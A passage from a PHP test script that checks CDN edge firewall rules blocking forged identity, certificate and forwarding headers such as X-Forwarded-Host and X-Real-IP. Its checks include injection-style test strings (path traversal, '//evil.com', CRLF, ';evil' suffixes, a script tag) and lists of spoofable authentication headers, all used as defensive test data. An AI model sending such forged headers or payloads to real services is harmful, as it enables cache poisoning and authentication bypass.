		'secpreset_cdn_poison_xsslclientdn_v1' => 'X-SSL-Client-DN',
		'secpreset_cdn_poison_xfwdtlsclientcert_v1' => 'X-Forwarded-Tls-Client-Cert',
		'secpreset_cdn_poison_xclientcerthdr_v1' => 'X-Client-Cert',
		'secpreset_cdn_poison_sslclientcert_v1' => 'SSL_CLIENT_CERT',
		'secpreset_cdn_poison_sslclientdn_v1' => 'SSL_CLIENT_S_DN',
		'secpreset_cdn_poison_xmsprincipalname_v1' => 'X-MS-CLIENT-PRINCIPAL-NAME',
		'secpreset_cdn_poison_xamznoidcidentity_v1' => 'X-Amzn-Oidc-Identity',
		'secpreset_cdn_poison_xgoogauthuserid_v1' => 'X-Goog-Authenticated-User-Id',
		'secpreset_cdn_poison_xauthreqpref_v1' => 'X-Auth-Request-Preferred-Username',
		'secpreset_cdn_poison_xremotegroups_v1' => 'X-Remote-Groups',
		'secpreset_cdn_poison_xauthreqroles_v1' => 'X-Auth-Request-Roles',
	);
	$round128CdnOk = true;
	foreach ($round128Cdn as $chainName => $headerName) {
		if (!isset($edgeChains[$chainName])
			|| $edgeChains[$chainName]['table'] !== '!sec_cdn_edge'
			|| $edgeChains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($edgeChains[$chainName]['models']['acl_header'])
			|| $edgeChains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($edgeChains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($edgeChains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $edgeChains[$chainName]['models']['acl_header']['val'] !== '.*') {
			$round128CdnOk = false;
		}
	}
	ext_check('CDN 边缘拦截 Proxy-Authorization 与 mTLS/云身份补充伪造头', $round128CdnOk);
	$round129Cdn = array(
		'secpreset_cdn_poison_xauthreqtoken_v1' => 'X-Auth-Request-Access-Token',
		'secpreset_cdn_poison_xauthreqidtoken_v1' => 'X-Auth-Request-Id-Token',
		'secpreset_cdn_poison_xfwdtoken_v1' => 'X-Forwarded-Access-Token',
		'secpreset_cdn_poison_xfwdidtoken_v1' => 'X-Forwarded-Id-Token',
		'secpreset_cdn_poison_xsslclientserial_v1' => 'X-SSL-Client-Serial',
		'secpreset_cdn_poison_xsslclientidn_v1' => 'X-SSL-Client-I-DN',
		'secpreset_cdn_poison_xfwdcertchain_v1' => 'X-Forwarded-Client-Cert-Chain',
		'secpreset_cdn_poison_xorigemail_v1' => 'X-Original-Email',
		'secpreset_cdn_poison_xremoteemail_v1' => 'X-Remote-Email',
	);
	$round129CdnOk = true;
	foreach ($round129Cdn as $chainName => $headerName) {
		if (!isset($edgeChains[$chainName])
			|| $edgeChains[$chainName]['table'] !== '!sec_cdn_edge'
			|| $edgeChains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($edgeChains[$chainName]['models']['acl_header'])
			|| $edgeChains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($edgeChains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($edgeChains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $edgeChains[$chainName]['models']['acl_header']['val'] !== '.*') {
			$round129CdnOk = false;
		}
	}
	ext_check('CDN 边缘拦截访问令牌/mTLS 补充/邮箱身份伪造头', $round129CdnOk);
	$round133Cdn = array(
		'secpreset_cdn_poison_xsslclientfpr_v1' => 'X-SSL-Client-Fingerprint',
		'secpreset_cdn_poison_xsslclientcertfpr_v1' => 'X-SSL-Client-Cert-Fingerprint',
		'secpreset_cdn_poison_xclientcertfpr_v1' => 'X-Client-Cert-Fingerprint',
		'secpreset_cdn_poison_xfwdcertfpr_v1' => 'X-Forwarded-Client-Cert-Fingerprint',
		'secpreset_cdn_poison_xsslclientsan_v1' => 'X-SSL-Client-San',
		'secpreset_cdn_poison_xclientcertdn_v1' => 'X-Client-Cert-DN',
	);
	$round133CdnOk = true;
	foreach ($round133Cdn as $chainName => $headerName) {
		if (!isset($edgeChains[$chainName])
			|| $edgeChains[$chainName]['table'] !== '!sec_cdn_edge'
			|| $edgeChains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($edgeChains[$chainName]['models']['acl_header'])
			|| $edgeChains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($edgeChains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($edgeChains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $edgeChains[$chainName]['models']['acl_header']['val'] !== '.*') {
			$round133CdnOk = false;
		}
	}
	ext_check('CDN 边缘拦截 mTLS 指纹/SAN/DN 伪造头并聚合到已有特性', $round133CdnOk);

ext_check('CDN 边缘校验 X-Forwarded-Proto 非法协议值并聚合到已有特性',
	isset($edgeChains['secpreset_cdn_poison_xproto_v1'])
	&& $edgeChains['secpreset_cdn_poison_xproto_v1']['table'] === '!sec_cdn_edge'
	&& $edgeChains['secpreset_cdn_poison_xproto_v1']['arr']['action'] === 'deny'
	&& isset($edgeChains['secpreset_cdn_poison_xproto_v1']['models']['acl_header#present'],
		$edgeChains['secpreset_cdn_poison_xproto_v1']['models']['acl_header#allow'])
	&& $edgeChains['secpreset_cdn_poison_xproto_v1']['models']['acl_header#present']['header'] === 'X-Forwarded-Proto'
	&& $edgeChains['secpreset_cdn_poison_xproto_v1']['models']['acl_header#allow']['header'] === 'X-Forwarded-Proto'
	&& intval($edgeChains['secpreset_cdn_poison_xproto_v1']['models']['acl_header#allow']['revers']) === 1
	&& preg_match('~' . $edgeChains['secpreset_cdn_poison_xproto_v1']['models']['acl_header#allow']['val'] . '~i', 'https,http') === 1
	&& preg_match('~' . $edgeChains['secpreset_cdn_poison_xproto_v1']['models']['acl_header#allow']['val'] . '~i', 'javascript') === 0);
	$cdnXport = isset($edgeChains['secpreset_cdn_poison_xport_v1']) ? $edgeChains['secpreset_cdn_poison_xport_v1'] : null;
	$cdnPortRe = is_array($cdnXport) && isset($cdnXport['models']['acl_header#allow']['val'])
		? '~' . $cdnXport['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Forwarded-Port 非法端口污染（缺头放行）',
		is_array($cdnXport) && $cdnXport['table'] === '!sec_cdn_edge'
		&& $cdnXport['arr']['action'] === 'deny'
		&& isset($cdnXport['models']['acl_header#present'], $cdnXport['models']['acl_header#allow'])
		&& $cdnXport['models']['acl_header#present']['header'] === 'X-Forwarded-Port'
		&& $cdnXport['models']['acl_header#allow']['header'] === 'X-Forwarded-Port'
		&& intval($cdnXport['models']['acl_header#allow']['revers']) === 1
		&& $cdnPortRe !== ''
		&& preg_match($cdnPortRe, '443') === 1
		&& preg_match($cdnPortRe, '443,8443') === 1
		&& preg_match($cdnPortRe, '65535') === 1
		&& preg_match($cdnPortRe, '0') === 0
		&& preg_match($cdnPortRe, '65536') === 0
		&& preg_match($cdnPortRe, 'abc') === 0
		&& preg_match($cdnPortRe, '443,evil') === 0);
	$cdnOrigProto = isset($edgeChains['secpreset_cdn_poison_xorigproto_v1']) ? $edgeChains['secpreset_cdn_poison_xorigproto_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Original-Proto 协议覆盖污染头',
		is_array($cdnOrigProto) && $cdnOrigProto['table'] === '!sec_cdn_edge'
		&& $cdnOrigProto['arr']['action'] === 'deny'
		&& $cdnOrigProto['models']['acl_header']['header'] === 'X-Original-Proto'
		&& intval($cdnOrigProto['models']['acl_header']['regex']) === 1
		&& $cdnOrigProto['models']['acl_header']['val'] === '.*');
	$cdnXscheme = isset($edgeChains['secpreset_cdn_poison_xscheme_v1']) ? $edgeChains['secpreset_cdn_poison_xscheme_v1'] : null;
	$cdnSchemeRe = is_array($cdnXscheme) && isset($cdnXscheme['models']['acl_header#allow']['val'])
		? '~' . $cdnXscheme['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Forwarded-Scheme 非法协议污染（缺头放行）',
		is_array($cdnXscheme) && $cdnXscheme['table'] === '!sec_cdn_edge'
		&& $cdnXscheme['arr']['action'] === 'deny'
		&& isset($cdnXscheme['models']['acl_header#present'], $cdnXscheme['models']['acl_header#allow'])
		&& $cdnXscheme['models']['acl_header#present']['header'] === 'X-Forwarded-Scheme'
		&& $cdnXscheme['models']['acl_header#allow']['header'] === 'X-Forwarded-Scheme'
		&& intval($cdnXscheme['models']['acl_header#allow']['revers']) === 1
		&& $cdnSchemeRe !== ''
		&& preg_match($cdnSchemeRe, 'https') === 1
		&& preg_match($cdnSchemeRe, 'https,http') === 1
		&& preg_match($cdnSchemeRe, 'javascript') === 0);
	$cdnXssl = isset($edgeChains['secpreset_cdn_poison_xssl_v1']) ? $edgeChains['secpreset_cdn_poison_xssl_v1'] : null;
	$cdnSslRe = is_array($cdnXssl) && isset($cdnXssl['models']['acl_header#allow']['val'])
		? '~' . $cdnXssl['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Forwarded-Ssl 非法布尔污染（缺头放行）',
		is_array($cdnXssl) && $cdnXssl['table'] === '!sec_cdn_edge'
		&& $cdnXssl['arr']['action'] === 'deny'
		&& isset($cdnXssl['models']['acl_header#present'], $cdnXssl['models']['acl_header#allow'])
		&& $cdnXssl['models']['acl_header#present']['header'] === 'X-Forwarded-Ssl'
		&& $cdnXssl['models']['acl_header#allow']['header'] === 'X-Forwarded-Ssl'
		&& intval($cdnXssl['models']['acl_header#allow']['revers']) === 1
		&& $cdnSslRe !== ''
		&& preg_match($cdnSslRe, 'on') === 1
		&& preg_match($cdnSslRe, 'off') === 1
		&& preg_match($cdnSslRe, 'true') === 1
		&& preg_match($cdnSslRe, 'on;evil') === 0
		&& preg_match($cdnSslRe, 'javascript') === 0);
	$cdnXprefix = isset($edgeChains['secpreset_cdn_poison_xprefix_v1']) ? $edgeChains['secpreset_cdn_poison_xprefix_v1'] : null;
	$cdnPrefixRe = is_array($cdnXprefix) && isset($cdnXprefix['models']['acl_header#allow']['val'])
		? '~' . $cdnXprefix['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Forwarded-Prefix 路径前缀污染（缺头放行）',
		is_array($cdnXprefix) && $cdnXprefix['table'] === '!sec_cdn_edge'
		&& $cdnXprefix['arr']['action'] === 'deny'
		&& isset($cdnXprefix['models']['acl_header#present'], $cdnXprefix['models']['acl_header#allow'])
		&& $cdnXprefix['models']['acl_header#present']['header'] === 'X-Forwarded-Prefix'
		&& $cdnXprefix['models']['acl_header#allow']['header'] === 'X-Forwarded-Prefix'
		&& intval($cdnXprefix['models']['acl_header#allow']['revers']) === 1
		&& $cdnPrefixRe !== ''
		&& preg_match($cdnPrefixRe, '/') === 1
		&& preg_match($cdnPrefixRe, '/app') === 1
		&& preg_match($cdnPrefixRe, '/app/v1/') === 1
		&& preg_match($cdnPrefixRe, '/.well-known') === 1
		&& preg_match($cdnPrefixRe, '//evil.com') === 0
		&& preg_match($cdnPrefixRe, '/../etc') === 0
		&& preg_match($cdnPrefixRe, '/a%2e%2e/b') === 0
		&& preg_match($cdnPrefixRe, '/app?x=1') === 0
		&& preg_match($cdnPrefixRe, 'http://evil') === 0);
	$cdnOrigMethod = isset($edgeChains['secpreset_cdn_poison_xorigmethod_v1']) ? $edgeChains['secpreset_cdn_poison_xorigmethod_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Original-Method 方法覆盖污染头',
		is_array($cdnOrigMethod) && $cdnOrigMethod['table'] === '!sec_cdn_edge'
		&& $cdnOrigMethod['arr']['action'] === 'deny'
		&& $cdnOrigMethod['models']['acl_header']['header'] === 'X-Original-Method'
		&& intval($cdnOrigMethod['models']['acl_header']['regex']) === 1
		&& $cdnOrigMethod['models']['acl_header']['val'] === '.*');
	$cdnOrigScheme = isset($edgeChains['secpreset_cdn_poison_xorigscheme_v1']) ? $edgeChains['secpreset_cdn_poison_xorigscheme_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Original-Scheme 协议覆盖污染头',
		is_array($cdnOrigScheme) && $cdnOrigScheme['table'] === '!sec_cdn_edge'
		&& $cdnOrigScheme['arr']['action'] === 'deny'
		&& $cdnOrigScheme['models']['acl_header']['header'] === 'X-Original-Scheme'
		&& intval($cdnOrigScheme['models']['acl_header']['regex']) === 1
		&& $cdnOrigScheme['models']['acl_header']['val'] === '.*');
	$cdnOrigQuery = isset($edgeChains['secpreset_cdn_poison_xorigquery_v1']) ? $edgeChains['secpreset_cdn_poison_xorigquery_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Original-Query 查询串覆盖污染头',
		is_array($cdnOrigQuery) && $cdnOrigQuery['table'] === '!sec_cdn_edge'
		&& $cdnOrigQuery['arr']['action'] === 'deny'
		&& $cdnOrigQuery['models']['acl_header']['header'] === 'X-Original-Query'
		&& intval($cdnOrigQuery['models']['acl_header']['regex']) === 1
		&& $cdnOrigQuery['models']['acl_header']['val'] === '.*');
	$cdnOrigPath = isset($edgeChains['secpreset_cdn_poison_xorigpath_v1']) ? $edgeChains['secpreset_cdn_poison_xorigpath_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Original-Path 路径覆盖污染头',
		is_array($cdnOrigPath) && $cdnOrigPath['table'] === '!sec_cdn_edge'
		&& $cdnOrigPath['arr']['action'] === 'deny'
		&& $cdnOrigPath['models']['acl_header']['header'] === 'X-Original-Path'
		&& intval($cdnOrigPath['models']['acl_header']['regex']) === 1
		&& $cdnOrigPath['models']['acl_header']['val'] === '.*');
	$cdnFwdUri = isset($edgeChains['secpreset_cdn_poison_xfwdui_v1']) ? $edgeChains['secpreset_cdn_poison_xfwdui_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Forwarded-Uri 路径覆盖污染头',
		is_array($cdnFwdUri) && $cdnFwdUri['table'] === '!sec_cdn_edge'
		&& $cdnFwdUri['arr']['action'] === 'deny'
		&& $cdnFwdUri['models']['acl_header']['header'] === 'X-Forwarded-Uri'
		&& intval($cdnFwdUri['models']['acl_header']['regex']) === 1
		&& $cdnFwdUri['models']['acl_header']['val'] === '.*');
	$cdnOrigDomain = isset($edgeChains['secpreset_cdn_poison_xorigdomain_v1']) ? $edgeChains['secpreset_cdn_poison_xorigdomain_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Original-Domain 域名覆盖污染头',
		is_array($cdnOrigDomain) && $cdnOrigDomain['table'] === '!sec_cdn_edge'
		&& $cdnOrigDomain['arr']['action'] === 'deny'
		&& $cdnOrigDomain['models']['acl_header']['header'] === 'X-Original-Domain'
		&& intval($cdnOrigDomain['models']['acl_header']['regex']) === 1
		&& $cdnOrigDomain['models']['acl_header']['val'] === '.*');
	$cdnEnvoyOrig = isset($edgeChains['secpreset_cdn_poison_xenvoyorig_v1']) ? $edgeChains['secpreset_cdn_poison_xenvoyorig_v1'] : null;
	$cdnOrigReqUri = isset($edgeChains['secpreset_cdn_poison_xorigrequri_v1']) ? $edgeChains['secpreset_cdn_poison_xorigrequri_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Envoy-Original-Path 与 X-Original-Request-URI 覆盖污染头',
		is_array($cdnEnvoyOrig) && $cdnEnvoyOrig['table'] === '!sec_cdn_edge'
		&& $cdnEnvoyOrig['arr']['action'] === 'deny'
		&& $cdnEnvoyOrig['models']['acl_header']['header'] === 'X-Envoy-Original-Path'
		&& intval($cdnEnvoyOrig['models']['acl_header']['regex']) === 1
		&& $cdnEnvoyOrig['models']['acl_header']['val'] === '.*'
		&& is_array($cdnOrigReqUri) && $cdnOrigReqUri['table'] === '!sec_cdn_edge'
		&& $cdnOrigReqUri['arr']['action'] === 'deny'
		&& $cdnOrigReqUri['models']['acl_header']['header'] === 'X-Original-Request-URI'
		&& intval($cdnOrigReqUri['models']['acl_header']['regex']) === 1
		&& $cdnOrigReqUri['models']['acl_header']['val'] === '.*');
	$cdnXfwdMethod = isset($edgeChains['secpreset_cdn_poison_xfwdmethod_v1']) ? $edgeChains['secpreset_cdn_poison_xfwdmethod_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Forwarded-Method 方法覆盖污染头',
		is_array($cdnXfwdMethod) && $cdnXfwdMethod['table'] === '!sec_cdn_edge'
		&& $cdnXfwdMethod['arr']['action'] === 'deny'
		&& $cdnXfwdMethod['models']['acl_header']['header'] === 'X-Forwarded-Method'
		&& intval($cdnXfwdMethod['models']['acl_header']['regex']) === 1
		&& $cdnXfwdMethod['models']['acl_header']['val'] === '.*');
	$cdnXfwdContext = isset($edgeChains['secpreset_cdn_poison_xfwdcontext_v1']) ? $edgeChains['secpreset_cdn_poison_xfwdcontext_v1'] : null;
	$cdnScriptName = isset($edgeChains['secpreset_cdn_poison_xscriptname_v1']) ? $edgeChains['secpreset_cdn_poison_xscriptname_v1'] : null;
	ext_check('CDN 边缘拒绝 X-Forwarded-Context 与 X-Script-Name 前缀覆盖污染头',
		is_array($cdnXfwdContext) && $cdnXfwdContext['table'] === '!sec_cdn_edge'
		&& $cdnXfwdContext['arr']['action'] === 'deny'
		&& $cdnXfwdContext['models']['acl_header']['header'] === 'X-Forwarded-Context'
		&& intval($cdnXfwdContext['models']['acl_header']['regex']) === 1
		&& $cdnXfwdContext['models']['acl_header']['val'] === '.*'
		&& is_array($cdnScriptName) && $cdnScriptName['table'] === '!sec_cdn_edge'
		&& $cdnScriptName['arr']['action'] === 'deny'
		&& $cdnScriptName['models']['acl_header']['header'] === 'X-Script-Name'
		&& intval($cdnScriptName['models']['acl_header']['regex']) === 1
		&& $cdnScriptName['models']['acl_header']['val'] === '.*');
	$cdnXhost = isset($edgeChains['secpreset_cdn_poison_xhost_v1']) ? $edgeChains['secpreset_cdn_poison_xhost_v1'] : null;
	$cdnXhostRe = is_array($cdnXhost) && isset($cdnXhost['models']['acl_header#allow']['val'])
		? '~' . $cdnXhost['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Forwarded-Host 主机列表语法防缓存投毒（缺头放行）',
		is_array($cdnXhost) && $cdnXhost['table'] === '!sec_cdn_edge'
		&& $cdnXhost['arr']['action'] === 'deny'
		&& isset($cdnXhost['models']['acl_header#present'], $cdnXhost['models']['acl_header#allow'])
		&& $cdnXhost['models']['acl_header#present']['header'] === 'X-Forwarded-Host'
		&& $cdnXhost['models']['acl_header#allow']['header'] === 'X-Forwarded-Host'
		&& intval($cdnXhost['models']['acl_header#allow']['revers']) === 1
		&& $cdnXhostRe !== ''
		&& preg_match($cdnXhostRe, 'example.com') === 1
		&& preg_match($cdnXhostRe, 'cdn.example.com:8443') === 1
		&& preg_match($cdnXhostRe, 'example.com, cdn.example.com') === 1
		&& preg_match($cdnXhostRe, '[2001:db8::1]:443') === 1
		&& preg_match($cdnXhostRe, 'example.com/path') === 0
		&& preg_match($cdnXhostRe, 'example.com evil') === 0
		&& preg_match($cdnXhostRe, 'example.com;x') === 0
		&& preg_match($cdnXhostRe, '//evil.com') === 0
		&& preg_match($cdnXhostRe, 'example.com%0d') === 0);
	$cdnXprotocol = isset($edgeChains['secpreset_cdn_poison_xprotocol_v1']) ? $edgeChains['secpreset_cdn_poison_xprotocol_v1'] : null;
	$cdnProtocolRe = is_array($cdnXprotocol) && isset($cdnXprotocol['models']['acl_header#allow']['val'])
		? '~' . $cdnXprotocol['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Forwarded-Protocol 非法协议污染（缺头放行）',
		is_array($cdnXprotocol) && $cdnXprotocol['table'] === '!sec_cdn_edge'
		&& $cdnXprotocol['arr']['action'] === 'deny'
		&& isset($cdnXprotocol['models']['acl_header#present'], $cdnXprotocol['models']['acl_header#allow'])
		&& $cdnXprotocol['models']['acl_header#present']['header'] === 'X-Forwarded-Protocol'
		&& $cdnXprotocol['models']['acl_header#allow']['header'] === 'X-Forwarded-Protocol'
		&& intval($cdnXprotocol['models']['acl_header#allow']['revers']) === 1
		&& $cdnProtocolRe !== ''
		&& preg_match($cdnProtocolRe, 'https') === 1
		&& preg_match($cdnProtocolRe, 'https,http') === 1
		&& preg_match($cdnProtocolRe, 'wss') === 1
		&& preg_match($cdnProtocolRe, 'javascript') === 0);
	$cdnFeh = isset($edgeChains['secpreset_cdn_poison_frontendhttps_v1']) ? $edgeChains['secpreset_cdn_poison_frontendhttps_v1'] : null;
	$cdnFehRe = is_array($cdnFeh) && isset($cdnFeh['models']['acl_header#allow']['val'])
		? '~' . $cdnFeh['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 Front-End-Https 非法布尔污染（缺头放行）',
		is_array($cdnFeh) && $cdnFeh['table'] === '!sec_cdn_edge'
		&& $cdnFeh['arr']['action'] === 'deny'
		&& isset($cdnFeh['models']['acl_header#present'], $cdnFeh['models']['acl_header#allow'])
		&& $cdnFeh['models']['acl_header#present']['header'] === 'Front-End-Https'
		&& $cdnFeh['models']['acl_header#allow']['header'] === 'Front-End-Https'
		&& intval($cdnFeh['models']['acl_header#allow']['revers']) === 1
		&& $cdnFehRe !== ''
		&& preg_match($cdnFehRe, 'on') === 1
		&& preg_match($cdnFehRe, 'off') === 1
		&& preg_match($cdnFehRe, 'on;evil') === 0
		&& preg_match($cdnFehRe, 'javascript') === 0);
	$cdnXpath = isset($edgeChains['secpreset_cdn_poison_xpath_v1']) ? $edgeChains['secpreset_cdn_poison_xpath_v1'] : null;
	$cdnXpathRe = is_array($cdnXpath) && isset($cdnXpath['models']['acl_header#allow']['val'])
		? '~' . $cdnXpath['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Forwarded-Path 路径前缀污染（缺头放行）',
		is_array($cdnXpath) && $cdnXpath['table'] === '!sec_cdn_edge'
		&& $cdnXpath['arr']['action'] === 'deny'
		&& isset($cdnXpath['models']['acl_header#present'], $cdnXpath['models']['acl_header#allow'])
		&& $cdnXpath['models']['acl_header#present']['header'] === 'X-Forwarded-Path'
		&& $cdnXpath['models']['acl_header#allow']['header'] === 'X-Forwarded-Path'
		&& intval($cdnXpath['models']['acl_header#allow']['revers']) === 1
		&& $cdnXpathRe !== ''
		&& preg_match($cdnXpathRe, '/app/v1') === 1
		&& preg_match($cdnXpathRe, '//evil.com') === 0
		&& preg_match($cdnXpathRe, '/../etc') === 0
		&& preg_match($cdnXpathRe, '/a%2e%2e/b') === 0);
	$cdnXrealip = isset($edgeChains['secpreset_cdn_poison_xrealip_v1']) ? $edgeChains['secpreset_cdn_poison_xrealip_v1'] : null;
	$cdnXrealipRe = is_array($cdnXrealip) && isset($cdnXrealip['models']['acl_header#allow']['val'])
		? '~' . $cdnXrealip['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Real-IP 非法地址污染（缺头放行）',
		is_array($cdnXrealip) && $cdnXrealip['table'] === '!sec_cdn_edge'
		&& $cdnXrealip['arr']['action'] === 'deny'
		&& isset($cdnXrealip['models']['acl_header#present'], $cdnXrealip['models']['acl_header#allow'])
		&& $cdnXrealip['models']['acl_header#present']['header'] === 'X-Real-IP'
		&& $cdnXrealip['models']['acl_header#allow']['header'] === 'X-Real-IP'
		&& intval($cdnXrealip['models']['acl_header#allow']['revers']) === 1
		&& $cdnXrealipRe !== ''
		&& preg_match($cdnXrealipRe, '203.0.113.10') === 1
		&& preg_match($cdnXrealipRe, '2001:db8::1') === 1
		&& preg_match($cdnXrealipRe, '203.0.113.10, 198.51.100.7') === 1
		&& preg_match($cdnXrealipRe, 'evil') === 0
		&& preg_match($cdnXrealipRe, '203.0.113.10;x') === 0
		&& preg_match($cdnXrealipRe, '203.0.113.10/path') === 0);
	$cdnXserver = isset($edgeChains['secpreset_cdn_poison_xserver_v1']) ? $edgeChains['secpreset_cdn_poison_xserver_v1'] : null;
	$cdnXserverRe = is_array($cdnXserver) && isset($cdnXserver['models']['acl_header#allow']['val'])
		? '~' . $cdnXserver['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Forwarded-Server 主机语法污染（缺头放行）',
		is_array($cdnXserver) && $cdnXserver['table'] === '!sec_cdn_edge'
		&& $cdnXserver['arr']['action'] === 'deny'
		&& isset($cdnXserver['models']['acl_header#present'], $cdnXserver['models']['acl_header#allow'])
		&& $cdnXserver['models']['acl_header#present']['header'] === 'X-Forwarded-Server'
		&& $cdnXserver['models']['acl_header#allow']['header'] === 'X-Forwarded-Server'
		&& intval($cdnXserver['models']['acl_header#allow']['revers']) === 1
		&& $cdnXserverRe !== ''
		&& preg_match($cdnXserverRe, 'proxy.internal') === 1
		&& preg_match($cdnXserverRe, 'cdn.example.com:8443') === 1
		&& preg_match($cdnXserverRe, 'proxy.internal, cdn.example.com') === 1
		&& preg_match($cdnXserverRe, 'proxy evil') === 0
		&& preg_match($cdnXserverRe, 'proxy/path') === 0
		&& preg_match($cdnXserverRe, 'proxy;evil') === 0);
	$cdnXff = isset($edgeChains['secpreset_cdn_poison_xff_v1']) ? $edgeChains['secpreset_cdn_poison_xff_v1'] : null;
	$cdnXffRe = is_array($cdnXff) && isset($cdnXff['models']['acl_header#allow']['val'])
		? '~' . $cdnXff['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 X-Forwarded-For 地址列表污染（缺头放行）',
		is_array($cdnXff) && $cdnXff['table'] === '!sec_cdn_edge'
		&& $cdnXff['arr']['action'] === 'deny'
		&& isset($cdnXff['models']['acl_header#present'], $cdnXff['models']['acl_header#allow'])
		&& $cdnXff['models']['acl_header#present']['header'] === 'X-Forwarded-For'
		&& $cdnXff['models']['acl_header#allow']['header'] === 'X-Forwarded-For'
		&& intval($cdnXff['models']['acl_header#allow']['revers']) === 1
		&& $cdnXffRe !== ''
		&& preg_match($cdnXffRe, '203.0.113.10') === 1
		&& preg_match($cdnXffRe, '203.0.113.10, 198.51.100.7') === 1
		&& preg_match($cdnXffRe, '2001:db8::1') === 1
		&& preg_match($cdnXffRe, 'unknown') === 1
		&& preg_match($cdnXffRe, 'evil') === 0
		&& preg_match($cdnXffRe, '203.0.113.10;x') === 0
		&& preg_match($cdnXffRe, '203.0.113.10/path') === 0);
	$cdnFwd = isset($edgeChains['secpreset_cdn_poison_forwarded_v1']) ? $edgeChains['secpreset_cdn_poison_forwarded_v1'] : null;
	$cdnFwdRe = is_array($cdnFwd) && isset($cdnFwd['models']['acl_header#allow']['val'])
		? '~' . $cdnFwd['models']['acl_header#allow']['val'] . '~i' : '';
	ext_check('CDN 边缘校验 Forwarded 转发头语法污染（缺头放行）',
		is_array($cdnFwd) && $cdnFwd['table'] === '!sec_cdn_edge'
		&& $cdnFwd['arr']['action'] === 'deny'
		&& isset($cdnFwd['models']['acl_header#present'], $cdnFwd['models']['acl_header#allow'])
		&& $cdnFwd['models']['acl_header#present']['header'] === 'Forwarded'
		&& $cdnFwd['models']['acl_header#allow']['header'] === 'Forwarded'
		&& intval($cdnFwd['models']['acl_header#allow']['revers']) === 1
		&& $cdnFwdRe !== ''
		&& preg_match($cdnFwdRe, 'for=192.0.2.43') === 1
		&& preg_match($cdnFwdRe, 'for=192.0.2.60;proto=http;by=203.0.113.43') === 1
		&& preg_match($cdnFwdRe, 'proto=https;host=example.com') === 1
		&& preg_match($cdnFwdRe, 'for=192.0.2.43 <script>') === 0
		&& preg_match($cdnFwdRe, 'for=1.2.3.4/path') === 0
		&& preg_match($cdnFwdRe, 'for=1.2.3.4;eval{') === 0);
	$cdnHost = isset($edgeChains['secpreset_cdn_poison_host_v1']) ? $edgeChains['secpreset_cdn_poison_host_v1'] : null;
	$cdnHostRe = is_array($cdnHost) && isset($cdnHost['models']['acl_header#allow']['val'])
		? '~' . $cdnHost['models']['acl_header#allow']['val'] . '~' : '';
	ext_check('CDN 边缘校验 Host 主机语法防缓存投毒（缺头放行）',
		is_array($cdnHost) && $cdnHost['table'] === '!sec_cdn_edge'
		&& $cdnHost['arr']['action'] === 'deny'
		&& isset($cdnHost['models']['acl_header#present'], $cdnHost['models']['acl_header#allow'])
		&& $cdnHost['models']['acl_header#present']['header'] === 'Host'
		&& $cdnHost['models']['acl_header#present']['val'] === '.*'
		&& $cdnHost['models']['acl_header#allow']['header'] === 'Host'
		&& intval($cdnHost['models']['acl_header#allow']['revers']) === 1
		&& $cdnHostRe !== ''
		&& preg_match($cdnHostRe, 'example.com') === 1
		&& preg_match($cdnHostRe, 'example.com:8443') === 1
		&& preg_match($cdnHostRe, '[2001:db8::1]:443') === 1
		&& preg_match($cdnHostRe, '127.0.0.1') === 1
		&& preg_match($cdnHostRe, 'example.com/path') === 0
		&& preg_match($cdnHostRe, 'example.com evil') === 0
		&& preg_match($cdnHostRe, 'example.com;x') === 0
		&& preg_match($cdnHostRe, '//evil.com') === 0);
	$cdnClientIpRules = array(
		'secpreset_cdn_poison_xclientip_v1' => 'X-Client-IP',
		'secpreset_cdn_poison_clientip_v1' => 'Client-IP',
	);
	$cdnClientIpOk = true;
	foreach ($cdnClientIpRules as $chainName => $headerName) {
		$chain = isset($edgeChains[$chainName]) ? $edgeChains[$chainName] : null;
		$re = is_array($chain) && isset($chain['models']['acl_header#allow']['val'])
			? '~' . $chain['models']['acl_header#allow']['val'] . '~i' : '';
		if (!is_array($chain) || $chain['table'] !== '!sec_cdn_edge'
			|| $chain['arr']['action'] !== 'deny'
			|| !isset($chain['models']['acl_header#present'], $chain['models']['acl_header#allow'])
			|| $chain['models']['acl_header#present']['header'] !== $headerName
			|| intval($chain['models']['acl_header#present']['regex']) !== 1
			|| $chain['models']['acl_header#present']['val'] !== '.*'
			|| $chain['models']['acl_header#allow']['header'] !== $headerName
			|| intval($chain['models']['acl_header#allow']['revers']) !== 1
			|| $re === ''
			|| preg_match($re, '203.0.113.10') !== 1
			|| preg_match($re, '2001:db8::1') !== 1
			|| preg_match($re, '203.0.113.10, 198.51.100.7') !== 1
			|| preg_match($re, 'evil') !== 0
			|| preg_match($re, '203.0.113.10;x') !== 0
